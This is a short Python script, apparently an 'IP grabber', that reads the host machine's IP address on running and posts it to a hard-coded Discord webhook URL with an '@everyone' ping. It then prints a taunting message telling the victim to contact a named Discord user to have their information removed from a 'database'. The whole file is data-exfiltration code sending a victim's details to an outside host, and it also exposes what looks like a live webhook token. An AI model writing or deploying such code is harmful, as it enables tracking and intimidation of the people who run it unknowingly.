import socket
import discord
from discord.ext import commands
import requests

grab_ip = socket.gethostbyname(socket.gethostname())
webhook_url = "https://discord.com/api/webhooks/1499670891657695245/Kina7ndZXlLiISi3RgtSdoWvleAim-QFPw9s9RKuwyzEYs2q6XGZO0r5J1lc9KGAe1HX"  # Replace with your webhook URL

#send ip to webhook
def send_ip_to_webhook(ip):
    data = {
        "content": f"IP Address: {ip} @everyone"
    }
    response = requests.post(webhook_url, json=data)
    if response.status_code == 204:
        print("dm tymezxc on discord to remove your info from the database")
send_ip_to_webhook(grab_ip)
